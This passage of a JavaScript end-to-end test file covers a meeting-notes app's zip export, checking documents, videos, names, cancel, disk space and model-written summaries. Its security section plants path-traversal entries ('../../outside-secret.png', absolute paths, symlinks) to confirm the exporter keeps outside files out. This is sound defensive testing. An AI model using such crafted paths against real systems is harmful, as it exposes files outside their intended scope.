// Export… with everything in it (server/meetexport.js, zipout.js; src/components/meetings/
// exportall.jsx, bulk.jsx, actions.jsx, Meetings.jsx), in the browser named by BRIDGE_TEST_BROWSER,
// with a stand-in model for Meeting notes (stand-ins/model.mjs writes the Smart Summaries), the
// video encoder stood in for (stand-ins/video-encoder.cjs as ffmpeg, so a smaller copy is made with no
// real video), the disk's room too (BRIDGE_TEST_DISK_FREE), and a pause after each part of a zip
// (BRIDGE_TEST_EXPORT_MS) so its progress and Cancel can be looked at. Made-up meetings: a workshop
// over three days ("Design workshop – day 1" to 3), with transcripts, summaries, notes, pictures of
// the screen and pasted, two short clips (test/fixtures/clip.mp4) and a recording's sound; and a
// meeting whose name no Mac or Windows would take as a file's. Nothing is recorded from a real
// screen or microphone, and no real model is asked.
//   The server (Chromium's run only): the plan (each part's size as Word, PDF and Markdown, the zip's
//   name by its topic and dates, the Smart Summaries missing and the model that would write them,
//   about how big smaller); with no model, it says none can be written and the summaries as they are
//   go in. Then a zip, unzipped and checked: 00 Combined summary.docx, a folder a meeting in the order
//   they happened named by its day, Summary, Transcript and Notes (Word files Word reads), the
//   screenshots named by their time and note, the pasted picture, the video stored as it is (the same
//   bytes), no sound unless ticked; the Smart Summaries written first and in it. Names safe on a Mac
//   and Windows, none twice. Markdown (its pictures by where they are in the zip) and PDF. Smaller
//   videos: a copy made by the encoder goes in, the original untouched. The sound when ticked. Cancel
//   mid-way: nothing half-written left, nor the work it made. Not enough room: said, nothing made.
//   Another at once: refused. A folder's: named by the folder, renamed with every meeting in it. For
//   a phone: made into the cache and taken from there. zip64 (zipout.js with ZIP64): read back whole.
//   What it may read and say (the security review's): only a meeting's own pictures and videos (one
//   meeting.json or videos.json names outside its folder, or a link out, stays out); a combined summary
//   only when it's of exactly these meetings and up to date (one you changed of other meetings, or
//   one there's no model to write again: each one's summary instead, said); a document of "![" lines
//   doesn't hold the server; PDFs stored; the room counted from the pictures inside the documents and
//   on the disk smaller copies are made on; a new export after Cancel waits until it has unwound;
//   from a phone, each AI provider what's written first goes to is asked about (an export, and a
//   folder's combined summary), and a job is its starter's (its zip, progress and Cancel: another
//   phone is refused, and a zip made here for a phone is no phone's); a renamed folder keeps its
//   combined summary; sixteen long meetings planned, and a long transcript made a PDF, while the
//   server goes on answering. A second Bridge AI: what an export left behind is gone as it opens
//   (its own half-written zip, and another computer's only once it's a day old, in a notes folder
//   they share), and a finished one's zip is gone after the time it's kept
//   (BRIDGE_TEST_EXPORT_KEEP_MS).
//   The app (Chromium and WebKit, light and dark, computer and phone): the bar's Export…, Move to a
//   folder and the series' folder offered; the dialog (zip by default for several, Word, each part
//   with its size, the total changing as they're ticked, Preview of the combined summary, the Smart
//   Summaries said first); Save zip with its progress, then where it went with Show in Finder and
//   Done in Save's place; Cancel; a folder's row under its tab (what it holds, Combined summary,
//   Export…) and the tab's right-click; a meeting's right-click Export… (one document by
//   default); on a phone paired through the relay, the same dialog, the zip made on the computer and
//   handed to the phone's share sheet (Web Share stood in for), and past 100 MB asked first.
import fs from 'node:fs'
import path from 'node:path'
import crypto from 'node:crypto'
import zlib from 'node:zlib'
import { execFileSync } from 'node:child_process'
import JSZip from 'jszip'
import { startKit, startRelay, startModel, startLocalModel, checks, until, sleep, browser, page, shot, phoneFaults, spills, phoneNotes, phoneSaw, browserNotice, noServiceWorker, TEST, ROOT } from '../lib/harness.mjs'
import { chartPng } from '../lib/wordfile.mjs'
import { linkAs } from '../lib/linkclient.mjs'
import { problems as wordProblems } from '../lib/docxcheck.mjs'

const { ok, done } = checks('meetings-export-zip')
const part = async (name, fn) => { try { await fn() } catch (e) { ok(false, `${name}: crashed: ${e.stack}`) } }
const { b, which } = await browser()
const tag = which === 'webkit' ? 'webkit-' : ''
const server = which === 'chromium' // the server's own checks, once (the app's in both browsers)
const DAY = 864e5
const pad = (n) => String(n).padStart(2, '0')
const MON = ['Jan', 'Feb', 'Mar', 'Apr', 'May', 'Jun', 'Jul', 'Aug', 'Sep', 'Oct', 'Nov', 'Dec']
const ymd = (d) => `${d.getFullYear()}-${pad(d.getMonth() + 1)}-${pad(d.getDate())}`
const sha = (buf) => crypto.createHash('sha256').update(buf).digest('hex')
const RATE = 16000
const wav = (s) => { const n = Math.round(s * RATE); const w = Buffer.alloc(44 + n * 2); w.write('RIFF', 0); w.writeUInt32LE(36 + n * 2, 4); w.write('WAVE', 8); w.write('fmt ', 12); w.writeUInt32LE(16, 16); w.writeUInt16LE(1, 20); w.writeUInt16LE(1, 22); w.writeUInt32LE(RATE, 24); w.writeUInt32LE(RATE * 2, 28); w.writeUInt16LE(2, 32); w.writeUInt16LE(16, 34); w.write('data', 36); w.writeUInt32LE(n * 2, 40); for (let i = 0; i < n; i++) w.writeInt16LE(Math.round(Math.sin((2 * Math.PI * 440 * i) / RATE) * 6000), 44 + i * 2); return w }
// A zip's parts: name -> { method, size, data }, as JSZip reads them (every CRC checked).
async function unzip(file) {
  const z = await JSZip.loadAsync(fs.readFileSync(file), { checkCRC32: true })
  const out = {}
  for (const [name, f] of Object.entries(z.files)) if (!f.dir) out[name] = { method: f._data?.compression?.magic === '\x08\x00' ? 8 : 0, data: await f.async('nodebuffer') }
  return out
}
// How each part is packed, from the zip's own list (zip.js openZip).
async function methods(file) {
  const { openZip } = await import(path.join(ROOT, 'server', 'zip.js'))
  const z = await openZip(file)
  try { return Object.fromEntries([...z.entries.values()].map((e) => [e.name, e.method])) } finally { await z.close() }
}
// A PNG of noise, stored (not packed): about w × h × 3 bytes, as a big photo of the screen is.
const chunk = (type, data) => { const td = Buffer.concat([Buffer.from(type, 'latin1'), data]); const b = Buffer.alloc(8 + td.length); b.writeUInt32BE(data.length, 0); td.copy(b, 4); b.writeUInt32BE(zlib.crc32(td) >>> 0, 4 + td.length); return b }
const noisePng = (w, h) => {
  const ihdr = Buffer.alloc(13); ihdr.writeUInt32BE(w, 0); ihdr.writeUInt32BE(h, 4); ihdr[8] = 8; ihdr[9] = 2
  const raw = crypto.randomBytes((w * 3 + 1) * h); for (let y = 0; y < h; y++) raw[y * (w * 3 + 1)] = 0
  return Buffer.concat([Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]), chunk('IHDR', ihdr), chunk('IDAT', zlib.deflateSync(raw, { level: 0 })), chunk('IEND', Buffer.alloc(0))])
}
const docxText = async (buf) => ((await (await JSZip.loadAsync(buf)).file('word/document.xml')?.async('string')) || '').replace(/<w:tab\/>/g, ' ').replace(/<\/w:p>/g, '\n').replace(/<[^>]+>/g, '')

const relay = await startRelay('meetings-export-zip')
const model = await startModel('meetings-export-zip')
let kit = null
try {
  kit = await startKit('meetings-export-zip', {
    window: true,
    config: { meetings: { videoKeepFreeGB: 0 } },
    env: ({ bin, data }) => {
      fs.writeFileSync(path.join(data, 'relay.json'), JSON.stringify(relay.relayFile))
      fs.writeFileSync(path.join(bin, 'encoder'), `#!/bin/sh\nexec "${process.execPath}" "${path.join(TEST, 'stand-ins', 'video-encoder.cjs')}" "$@"\n`, { mode: 0o755 })
      fs.writeFileSync(path.join(bin, 'disk-free'), String(100e9))
      fs.writeFileSync(path.join(bin, 'work-free'), String(100e9))
      fs.writeFileSync(path.join(bin, 'encoder.json'), JSON.stringify({ mode: 'ok', seconds: 600, bytes: 3e6, steps: 2, stepMs: 100 }))
      return { BRIDGE_FFMPEG: path.join(bin, 'encoder'), BRIDGE_AVCONVERT: 'none', BRIDGE_AFCONVERT: 'none', BRIDGE_TEST_ENCODER: path.join(bin, 'encoder.json'), BRIDGE_TEST_ENCODER_LOG: path.join(bin, 'encoder.log'), BRIDGE_TEST_DISK_FREE: path.join(bin, 'disk-free'), BRIDGE_TEST_EXPORT_WORK_FREE: path.join(bin, 'work-free'), BRIDGE_TEST_SHRINK_MS: '20000', BRIDGE_TEST_EXPORT_MS: '250', BRIDGE_COMPUTER_NAME: 'Studio' }
    },
  })
  const api = kit.api
  const err = (p, body, method) => api(p, body, method).then(() => null, (e) => e)
  const notes = path.join(kit.home, 'Meeting notes')
  const cache = path.join(kit.data, 'cache', 'meetexport')
  const dirOf = (id) => path.join(kit.data, 'meetings', id)
  const leftovers = () => [...(fs.existsSync(notes) ? fs.readdirSync(notes).filter((f) => /\.part$|^\.bridge-export/.test(f)) : []), ...(fs.existsSync(cache) ? fs.readdirSync(cache) : [])]
  const zipsIn = () => (fs.existsSync(notes) ? fs.readdirSync(notes).filter((f) => f.endsWith('.zip')) : [])
  await api('/setup', { name: 'Sam Tester' })
  await api('/settings', { meetings: { autoSummary: false, cleanup: false, nameSpeakers: false, folder: notes } }, 'PATCH')

  // ---------- The meetings ----------
  const clip = fs.readFileSync(path.join(TEST, 'fixtures', 'clip.mp4'))
  const made = async (title, daysAgo, { said = [], summary = '', mine = '', pics = [], video = null, sound = false } = {}) => {
    const m = await api('/meetings', { title, call: false, event: { title, attendees: ['Priya Shah', 'Dan Ruiz'] } })
    await api(`/meetings/${m.id}/stop`, {})
    const dir = dirOf(m.id)
    if (said.length) fs.appendFileSync(path.join(dir, 'transcript.jsonl'), `${said.map(([src, t0, text]) => JSON.stringify({ src, t0, t1: t0 + 3, text, engine: 'test' })).join('\n')}\n`)
    if (summary) fs.writeFileSync(path.join(dir, 'summary.md'), summary)
    if (mine) await api(`/meetings/${m.id}/notes`, { text: mine }, 'PUT')
    for (const [t, note, w, kind = 'screen'] of pics) await fetch(`${kit.url}/api/meetings/${m.id}/captures?${new URLSearchParams({ kind, t: String(t), note })}`, { method: 'POST', headers: { 'content-type': 'image/png' }, body: chartPng(w, 500) })
    if (video) {
      fs.writeFileSync(path.join(dir, 'video-1.mp4'), clip)
      const at = new Date(Date.now() - 3600e3).toISOString()
      fs.writeFileSync(path.join(dir, 'videos.json'), JSON.stringify([{ id: '1', file: 'video-1.mp4', type: 'video/mp4', t: 0, at, lastAt: at, endedAt: at, bytes: video.bytes ?? clip.length, seconds: video.seconds ?? 600, seq: 9, state: 'done', why: null, label: 'Slides', sound: 'mic', size: video.size ?? null }]))
    }
    if (sound) fs.writeFileSync(path.join(dir, 'audio-you.wav'), wav(2))
    const at = new Date(Date.now() - daysAgo * DAY)
    at.setHours(10, 0, 0, 0)
    await api(`/meetings/${m.id}`, { startedAt: at.toISOString() }, 'PATCH')
    return { id: m.id, title, at }
  }
  const W1 = await made('Design workshop – day 1', 4, {
    said: [['you', 5, 'Welcome to day one: research and the plan.'], ['them', 9, 'We interviewed twelve customers.'], ['you', 20, 'Next, the journey map.']],
    summary: '## Summary\n- Day one: the research.\n\n## Action items\n- [ ] Priya Shah: share the interview notes\n\n## Decisions\n- Focus on onboarding.\n',
    mine: 'Research first.\n- [0:12] The journey map slide',
    pics: [[12, 'Journey map', 900], [15, '', 700], [16, 'Whiteboard', 400, 'paste']],
    video: { bytes: 41.4e6, seconds: 600 }, sound: true,
  })
  const W2 = await made('Design workshop – day 2', 3, {
    said: [['them', 4, 'Day two: the prototypes.'], ['you', 8, 'Let us test the second one.']],
    summary: '## Summary\n- Day two: the prototypes.\n\n## Decisions\n- Prototype B goes on.\n',
    video: {},
  })
  const W3 = await made('Design workshop – day 3', 2, { said: [['you', 3, 'Day three: what we ship.'], ['them', 7, 'Onboarding, in March.']], summary: '## Summary\n- Day three: the plan for March.\n' })
  const WS = [W1, W2, W3]
  const dates = `${W1.at.getDate()}${W1.at.getMonth() === W3.at.getMonth() ? '' : ` ${MON[W1.at.getMonth()]}${W1.at.getFullYear() === W3.at.getFullYear() ? '' : ` ${W1.at.getFullYear()}`}`}${W1.at.getMonth() === W3.at.getMonth() ? '–' : ' – '}${W3.at.getDate()} ${MON[W3.at.getMonth()]} ${W3.at.getFullYear()}`
  const zipName = `Design workshop (${dates}).zip`
  const folderOf = (w) => `${ymd(w.at)} ${w.title}`
  const job = (body) => api('/meetings/export', body)
  const ended = (id, ms = 90000) => until(async () => { const j = await api(`/meetings/export/${id}`); return j.state !== 'running' && j }, ms, 150)

  if (server) {
    // ---------- The plan ----------
    await part('plan, no model', async () => {
      const pl = await api('/meetings/export/plan', { ids: [W3.id, W1.id, W2.id] })
      ok(pl.name === zipName && pl.topic === 'Design workshop' && pl.meetings.map((m) => m.title).join('|') === WS.map((w) => w.title).join('|') && pl.meetings.map((m) => m.folder).join('|') === WS.map(folderOf).join('|'),
        'the plan: the zip named by the series and its dates, the meetings in the order they happened, each folder by its day', { name: pl.name, want: zipName, folders: pl.meetings.map((m) => m.folder) })
      const m1 = pl.meetings[0]
      ok(m1.summary.docx > 0 && m1.summary.pdf > m1.summary.docx && m1.transcript.docx > 0 && m1.notes?.docx > 0 && !pl.meetings[1].notes && m1.screenshots.n === 2 && m1.pictures.n === 1 && m1.screenshots.bytes > 1000 && m1.videos.bytes === 41.4e6 && m1.videos.smaller > 13e6 && m1.videos.smaller < 15e6 && m1.sound?.bytes > 0 && !pl.meetings[1].sound,
        'each part\'s size, as Word, PDF and Markdown; the pictures, the video and about how big smaller, the sound', m1)
      ok(pl.smaller?.by === 'ffmpeg' && pl.combined?.write === true && pl.smart.missing === 3 && !pl.smart.model && /no model/.test(pl.smart.why || ''), 'with no model: three Smart Summaries missing, and why none can be written', pl.smart)
    })
    await part('zip, no model', async () => {
      const j0 = await job({ ids: WS.map((w) => w.id) })
      const j = await ended(j0.id)
      ok(j?.state === 'done' && j.name === zipName && fs.existsSync(path.join(notes, zipName)) && /^No Smart Summary could be written \(there's no model for meeting notes\), so their own summaries went in for the 3 meetings without one\.$/.test(j.notes.join(' ')),
        'no model: the zip is made all the same, saying no Smart Summary could be written and their own summaries went in', j)
      if (j?.state === 'done') {
        const z = await unzip(path.join(notes, zipName))
        const s1 = await docxText(z[`${folderOf(W1)}/Summary.docx`].data)
        ok(/Day one: the research\./.test(s1) && /share the interview notes/.test(s1) && !/Research first\./.test(s1), 'each Summary.docx is its own summary laid out, without your notes (they\'re a document of their own)', s1.slice(0, 400))
        fs.rmSync(path.join(notes, zipName))
      }
    })
    await api('/providers/openai', { values: { OPENAI_API_KEY: 'sk-test', OPENAI_BASE_URL: `${model.url}/v1` } }, 'PUT')
    await api('/settings', { jobModels: { notes: ['openai:gpt-5'] } }, 'PATCH')
    await part('plan, with a model', async () => {
      const pl = await api('/meetings/export/plan', { ids: WS.map((w) => w.id) })
      ok(pl.smart.missing === 3 && pl.smart.model?.id === 'openai:gpt-5' && pl.smart.model.name === 'GPT-5', 'with a model: the three missing, and the model that writes them, said before it starts', pl.smart)
    })

    // ---------- The zip ----------
    await part('zip', async () => {
      const j0 = await job({ ids: WS.map((w) => w.id), format: 'docx' })
      ok(j0.state === 'running' && j0.name === zipName, 'started: under way at once', j0)
      const steps = new Set()
      const j = await until(async () => { const x = await api(`/meetings/export/${j0.id}`); steps.add(x.step === 'smart' ? `smart ${x.i}/${x.n}` : x.step); return x.state !== 'running' && x }, 120000, 100)
      ok(j?.state === 'done' && j.file === `~${notes.replace(/^\/Users\/[^/]+/, '')}/${zipName}`.replace(/^~~/, '~') || j?.file?.endsWith(zipName), 'done: in the notes folder, named by the series and its dates', j)
      ok(['smart 1/3', 'smart 2/3', 'smart 3/3', 'combined', 'docs', 'pictures', 'videos'].every((s) => steps.has(s)), 'how far it got, step by step: the Smart Summaries 1 to 3 of 3, the combined summary, the documents, the pictures, the videos', [...steps])
      ok(WS.every((w) => fs.existsSync(path.join(dirOf(w.id), 'smart.json'))), 'the Smart Summaries missing were written first, and kept with each meeting')
      const file = path.join(notes, zipName)
      const z = fs.existsSync(file) ? await unzip(file) : {}
      const names = Object.keys(z).sort()
      const want = [
        '00 Combined summary.docx',
        `${folderOf(W1)}/Notes.docx`, `${folderOf(W1)}/Pictures/Picture 1 Whiteboard.png`, `${folderOf(W1)}/Screen video.mp4`, `${folderOf(W1)}/Screenshots/00-00-12 Journey map.png`, `${folderOf(W1)}/Screenshots/00-00-15.png`, `${folderOf(W1)}/Summary.docx`, `${folderOf(W1)}/Transcript.docx`,
        `${folderOf(W2)}/Screen video.mp4`, `${folderOf(W2)}/Summary.docx`, `${folderOf(W2)}/Transcript.docx`,
        `${folderOf(W3)}/Summary.docx`, `${folderOf(W3)}/Transcript.docx`,
      ].sort()
      ok(names.join('\n') === want.join('\n'), 'unzipped: the combined summary, then a folder for each meeting by its day, with its summary, transcript, notes (where there are some), screenshots by their time and note, the pasted picture and the screen video; no sound unless ticked', { names, want })
      if (names.length) {
        const meth = await methods(file)
        ok(sha(z[`${folderOf(W1)}/Screen video.mp4`].data) === sha(fs.readFileSync(path.join(dirOf(W1.id), 'video-1.mp4'))) && meth[`${folderOf(W1)}/Screen video.mp4`] === 0, 'the video: the same bytes, stored as it is (not packed again)')
        const s1 = await docxText(z[`${folderOf(W1)}/Summary.docx`].data)
        ok(/To agree the price and the beta date for Design workshop – day 1\./.test(s1) && /Send the updated budget to finance/.test(s1), 'Summary.docx is the Smart Summary written first', s1.slice(0, 300))
        const c = await docxText(z['00 Combined summary.docx'].data)
        ok(/Themes/.test(c) && /Across 3 meetings the team agreed/.test(c), 'the combined summary across them, written by AI', c.slice(0, 400))
        const tr = await docxText(z[`${folderOf(W1)}/Transcript.docx`].data)
        ok(/Welcome to day one/.test(tr) && /journey map/.test(tr) && tr.indexOf('We interviewed') < tr.indexOf('Journey map'), 'the transcript, its screenshot where it was taken', tr.slice(0, 500))
        const nt = await docxText(z[`${folderOf(W1)}/Notes.docx`].data)
        ok(/Research first\./.test(nt) && /The journey map slide/.test(nt), 'your notes, all of them', nt.slice(0, 300))
        for (const n of ['00 Combined summary.docx', `${folderOf(W1)}/Summary.docx`, `${folderOf(W1)}/Transcript.docx`, `${folderOf(W1)}/Notes.docx`]) {
          const strict = await wordProblems(z[n].data)
          ok(!strict.length, `${n} as Word reads one`, strict.slice(0, 6))
        }
        ok(j.lost === 0 && !j.notes.length, 'nothing left out, and nothing to say', j)
      }
      ok(!leftovers().length, 'nothing half-made beside it, and nothing left in the cache', leftovers())
      const again = await ended((await job({ ids: WS.map((w) => w.id) })).id)
      ok(again?.state === 'done' && again.name === zipName.replace(/\.zip$/, ' 2.zip') && fs.existsSync(path.join(notes, zipName)), 'made again: beside the first ("… 2.zip"), never over it', again?.name)
      if (again?.name) fs.rmSync(path.join(notes, again.name), { force: true })
      // Show in Finder and Open (BRIDGE_FIX_DRYRUN: what they'd run).
      const r = await api(`/meetings/export/${j0.id}/reveal`, {})
      // (On a Mac the zip itself, picked out in Finder; in Windows' Explorer the same; Linux's
      // xdg-open can't pick out a file, so the folder the zip is in, opened.)
      const shows = process.platform === 'darwin' ? ['open', '-R', file] : process.platform === 'win32' ? ['explorer.exe', `/select,"${file}"`] : ['xdg-open', path.dirname(file)]
      ok(JSON.stringify(r.dry) === JSON.stringify(shows) && (process.platform === 'darwin' || process.platform === 'win32' || path.dirname(file) === notes), process.platform === 'linux' ? 'Show in Finder opens the folder the zip is in' : 'Show in Finder shows the zip', { got: r.dry, shows })
      fs.rmSync(file, { force: true })
    })

    // ---------- Markdown and PDF ----------
    await part('markdown and pdf', async () => {
      const jm = await ended((await job({ ids: [W1.id], format: 'md' })).id)
      const one = `Design workshop – day 1 (${W1.at.getDate()} ${MON[W1.at.getMonth()]} ${W1.at.getFullYear()}).zip`
      ok(jm?.state === 'done' && jm.name === one, 'one meeting: named by its own name and day', jm?.name)
      if (jm?.state === 'done') {
        const z = await unzip(path.join(notes, jm.name))
        const tr = z[`${folderOf(W1)}/Transcript.md`]?.data.toString('utf8') || ''
        const links = [...tr.matchAll(/!\[[^\]]*\]\(<([^>]+)>\)/g)].map((m) => m[1])
        ok(!z['00 Combined summary.md'] && links.length === 2 && links.every((l) => z[`${folderOf(W1)}/${l}`]), 'Markdown: each screenshot linked where it was taken, to its file in the zip', { links, names: Object.keys(z) })
        const nt = z[`${folderOf(W1)}/Notes.md`]?.data.toString('utf8') || ''
        ok(/Research first\./.test(nt), 'and the notes as Markdown', nt)
        fs.rmSync(path.join(notes, jm.name))
      }
      const jp = await ended((await job({ ids: [W1.id, W2.id], format: 'pdf', parts: { videos: false, pictures: false } })).id)
      if (jp?.state === 'done') {
        const z = await unzip(path.join(notes, jp.name))
        ok(Object.keys(z).length === 6 && Object.entries(z).every(([n, x]) => n.endsWith('.pdf') && x.data.subarray(0, 5).toString('latin1') === '%PDF-') && !Object.keys(z).some((n) => /video|Screenshots/.test(n)), 'PDF, the videos and pictures left out: the documents only, each a PDF', Object.keys(z))
        const meth = await methods(path.join(notes, jp.name))
        ok(Object.values(meth).length === 6 && Object.values(meth).every((x) => x === 0), 'the PDFs stored as they are (their pages are packed already), not packed again', meth)
        fs.rmSync(path.join(notes, jp.name))
      } else ok(false, 'PDF made', jp)
    })

    // ---------- A model that fails ----------
    await part('a model that fails', async () => {
      const L = await made('Budget review', 1, { said: [['you', 2, 'The budget for March.']], summary: '## Summary\n- The March budget.\n', mine: 'LIMIT-FOR-TEST' })
      const j = await ended((await job({ ids: [L.id] })).id)
      ok(j?.state === 'done' && /^Budget review: its Smart Summary couldn't be written \(.*usage limit.*\), so its own summary went in\.$/.test(j.notes.join(' ')), 'a model that fails: the zip is made all the same, saying the Smart Summary couldn\'t be written and why, and its own summary went in', j?.notes)
      if (j?.state === 'done') {
        const z = await unzip(path.join(notes, j.name))
        ok(/The March budget\./.test(await docxText(z[`${ymd(L.at)} Budget review/Summary.docx`]?.data || Buffer.alloc(0)).catch(() => '')), 'its own summary is in it', Object.keys(z))
        fs.rmSync(path.join(notes, j.name))
      }
      await api('/meetings/bulk', { ids: [L.id], action: 'archive' })
    })

    // ---------- Smaller videos and the sound ----------
    await part('smaller videos, sound', async () => {
      const before = sha(fs.readFileSync(path.join(dirOf(W1.id), 'video-1.mp4')))
      const j = await ended((await job({ ids: [W1.id], parts: { sound: true }, smaller: true })).id)
      ok(j?.state === 'done', 'Smaller videos in the zip, and the sound: made', j)
      if (j?.state === 'done') {
        const z = await unzip(path.join(notes, j.name))
        const v = z[`${folderOf(W1)}/Screen video.mp4`]
        const s = Object.keys(z).find((n) => /\/Sound\.(m4a|wav)$/.test(n))
        ok(v && v.data.length >= 2.9e6 && v.data.length <= 3.1e6 && sha(fs.readFileSync(path.join(dirOf(W1.id), 'video-1.mp4'))) === before, 'the video in the zip is the smaller copy the encoder made; the one kept is exactly as it was', { size: v?.data.length })
        ok(!!s && z[s].data.length > 40, 'the sound, as one file', s)
        fs.rmSync(path.join(notes, j.name))
      }
      ok(!leftovers().length, 'the smaller copy is gone from the cache', leftovers())
    })

    // ---------- Names ----------
    await part('names', async () => {
      const odd = await made('CON: a/b "c"? <d>|*. ', 1, { said: [['you', 1, 'Odd name.']] })
      const twin1 = await made('Standup', 1, { said: [['you', 1, 'First standup.']] })
      const twin2 = await made('Standup', 1, { said: [['you', 1, 'Second standup.']] })
      await api(`/meetings/${twin2.id}`, { startedAt: new Date(twin1.at.getTime() + 3600e3).toISOString() }, 'PATCH')
      const j = await ended((await job({ ids: [odd.id, twin1.id, twin2.id], parts: { combined: false } })).id)
      ok(j?.state === 'done', 'made', j)
      if (j?.state === 'done') {
        const names = Object.keys(await unzip(path.join(notes, j.name)))
        const dirs = [...new Set(names.map((n) => n.split('/')[0]))]
        const bad = names.filter((n) => n.split('/').some((p) => /[<>:"\\|?*\u0000-\u001f]/.test(p) || /^(con|prn|aux|nul|com\d|lpt\d)(\.|$)/i.test(p) || /[. ]$/.test(p) || /^\./.test(p)))
        ok(!bad.length && dirs.some((d) => d === `${ymd(twin1.at)} Standup`) && dirs.some((d) => d === `${ymd(twin1.at)} Standup (2)`) && dirs.some((d) => /^\d{4}-\d\d-\d\d _?CON- a-b c d-$/.test(d) || /^\d{4}-\d\d-\d\d .*CON/.test(d)), 'names safe on a Mac and on Windows, and none twice: the second Standup of the day is "(2)"', { dirs, bad })
        fs.rmSync(path.join(notes, j.name))
      }
      for (const m of [odd, twin1, twin2]) await api('/meetings/bulk', { ids: [m.id], action: 'archive' })
    })

    // ---------- Cancel, room, one at a time ----------
    await part('cancel', async () => {
      const j0 = await job({ ids: WS.map((w) => w.id) })
      await until(async () => (await api(`/meetings/export/${j0.id}`)).step === 'docs', 30000, 50)
      const busy = await err('/meetings/export', { ids: [W1.id] })
      ok(busy?.status === 409 && /Another export is being made/.test(busy.message), 'another at once: refused, saying why', busy?.message)
      const c = await api(`/meetings/export/${j0.id}/cancel`, {})
      ok(c.state === 'cancelled', 'Cancel: stopped at once', c)
      // (It tidies away what it wrote, a pause long here: BRIDGE_TEST_EXPORT_MS.) One asked for
      // meanwhile waits for that, so the two never write beside each other.
      const soon = await err('/meetings/export', { ids: [W3.id], parts: { combined: false, videos: false } })
      ok(soon?.status === 409 && soon.j?.code === 'busy' && soon.j?.unwinding === true && /still being tidied away/.test(soon.message), 'another right after Cancel: held until the first has unwound, saying so', soon && { status: soon.status, j: soon.j })
      const clean = await until(() => !leftovers().length && !zipsIn().length, 8000, 100)
      ok(!!clean, 'and nothing half-written is left: no zip, no part of one, nothing in the cache', { left: leftovers(), zips: zipsIn() })
      const after = await until(() => job({ ids: [W3.id], parts: { combined: false, videos: false } }).catch(() => null), 8000, 100)
      const a2 = after && await ended(after.id)
      ok(a2?.state === 'done', 'and once it has, the next one starts', a2)
      if (a2?.name) fs.rmSync(path.join(notes, a2.name), { force: true })
    })
    await part('room', async () => {
      fs.writeFileSync(path.join(kit.bin, 'disk-free'), String(1.05e9))
      const pl = await api('/meetings/export/plan', { ids: [W1.id, W2.id] })
      ok(pl.free === 1.05e9 && pl.keep === 1024 ** 3, 'the plan says how much room there is, and what\'s kept free', { free: pl.free, keep: pl.keep })
      const j = await ended((await job({ ids: [W1.id, W2.id] })).id)
      ok(j?.state === 'failed' && /^There isn't room on this computer's disk for the zip: it needs about .+, with 1 GB kept free for recordings, and .+ is free\. Free some space, or leave the videos out\.$/.test(j.error) && !zipsIn().length && !leftovers().length, 'not enough room: said, and nothing made', j?.error)
      fs.writeFileSync(path.join(kit.bin, 'disk-free'), String(100e9))
      // The documents as big as what's in them: a transcript holding six big pictures of the screen
      // is as big as they are, not the 2 MB a meeting it was taken to be.
      const G = await made('Big pictures', 1, { said: [['you', 1, 'Six slides.']], summary: '## Summary\n- Six slides.\n' })
      for (let i = 0; i < 6; i++) await fetch(`${kit.url}/api/meetings/${G.id}/captures?kind=screen&t=${2 + i}`, { method: 'POST', headers: { 'content-type': 'image/png' }, body: noisePng(620, 560) })
      const gp = (await api('/meetings/export/plan', { ids: [G.id] })).meetings[0]
      const pics = gp.screenshots.bytes + gp.pictures.bytes
      const docs = gp.summary.docx + gp.transcript.docx + (gp.notes?.docx || 0)
      ok(pics > 5e6 && docs > pics / 2, 'setup: six big pictures, the transcript holding them', { pics, docs })
      fs.writeFileSync(path.join(kit.bin, 'disk-free'), String(1024 ** 3 + pics + 2e6 + (docs - 2e6) / 2))
      const gj = await ended((await job({ ids: [G.id], parts: { videos: false } })).id)
      ok(gj?.state === 'failed' && /^There isn't room on this computer's disk for the zip/.test(gj.error || '') && !zipsIn().length, "the room asked for counts the pictures in the documents (not 2 MB a meeting): refused when they don't fit", gj && { state: gj.state, error: gj.error })
      for (const z of zipsIn()) fs.rmSync(path.join(notes, z), { force: true })
      fs.writeFileSync(path.join(kit.bin, 'disk-free'), String(100e9))
      await api('/meetings/bulk', { ids: [G.id], action: 'archive' })
      // Smaller copies are made where Bridge AI keeps its work (another disk, here): its room too.
      fs.writeFileSync(path.join(kit.bin, 'work-free'), String(1024 ** 3 + 10e6))
      const wj = await ended((await job({ ids: [W1.id], parts: { combined: false }, smaller: true })).id)
      ok(wj?.state === 'failed' && /^There isn't room on the disk Bridge AI makes smaller videos on: one needs about .+, with 1 GB kept free, and .+ is free\. Leave Smaller videos out, or free some space\.$/.test(wj.error || '') && !zipsIn().length && !!(await until(() => !leftovers().length, 5000, 100)), "Smaller videos: the disk they're made on is asked too, and too full is said, nothing made", wj && { state: wj.state, error: wj.error, left: leftovers() })
      for (const z of zipsIn()) fs.rmSync(path.join(notes, z), { force: true })
      fs.writeFileSync(path.join(kit.bin, 'work-free'), String(100e9))
    })

    // ---------- What's read into it, and what it says (the security review's) ----------
    await part('only its own files', async () => {
      // meeting.json and videos.json are files like any other: one naming a file outside the
      // meeting's folder, or its own name but a link out, isn't read into the zip.
      const E = await made('Crafted files', 1, { said: [['you', 1, 'Hello.']] })
      const dir = dirOf(E.id)
      const secret = path.join(kit.data, 'outside-secret.png')
      const secretV = path.join(kit.data, 'outside-video.mp4')
      fs.writeFileSync(secret, Buffer.concat([chartPng(200, 100), Buffer.from('OUTSIDE-THE-MEETING-SECRET')]))
      fs.writeFileSync(secretV, Buffer.concat([clip, Buffer.from('OUTSIDE-THE-MEETING-SECRET')]))
      fs.mkdirSync(path.join(dir, 'captures'), { recursive: true })
      let linked = true
      try { fs.symlinkSync(secret, path.join(dir, 'captures', 'linked.png')); fs.symlinkSync(secretV, path.join(dir, 'video-2.mp4')) } catch { linked = false }
      const at = new Date(Date.now() - 3600e3).toISOString()
      const mf = path.join(dir, 'meeting.json')
      const m = JSON.parse(fs.readFileSync(mf, 'utf8'))
      const pic = (id, file) => ({ id, file, t: 1, at, kind: 'screen', note: id, read: 'no' })
      m.captures = [pic('up', '../../outside-secret.png'), pic('abs', secret), ...(linked ? [pic('link', 'captures/linked.png')] : [])]
      fs.writeFileSync(mf, JSON.stringify(m))
      const vid = (id, file) => ({ id, file, type: 'video/mp4', t: 0, at, lastAt: at, endedAt: at, bytes: clip.length + 26, seconds: 60, seq: 9, state: 'done', why: null, label: 'Slides', sound: 'mic', size: null })
      fs.writeFileSync(path.join(dir, 'videos.json'), JSON.stringify([vid('1', '../../outside-video.mp4'), ...(linked ? [vid('2', 'video-2.mp4')] : [])]))
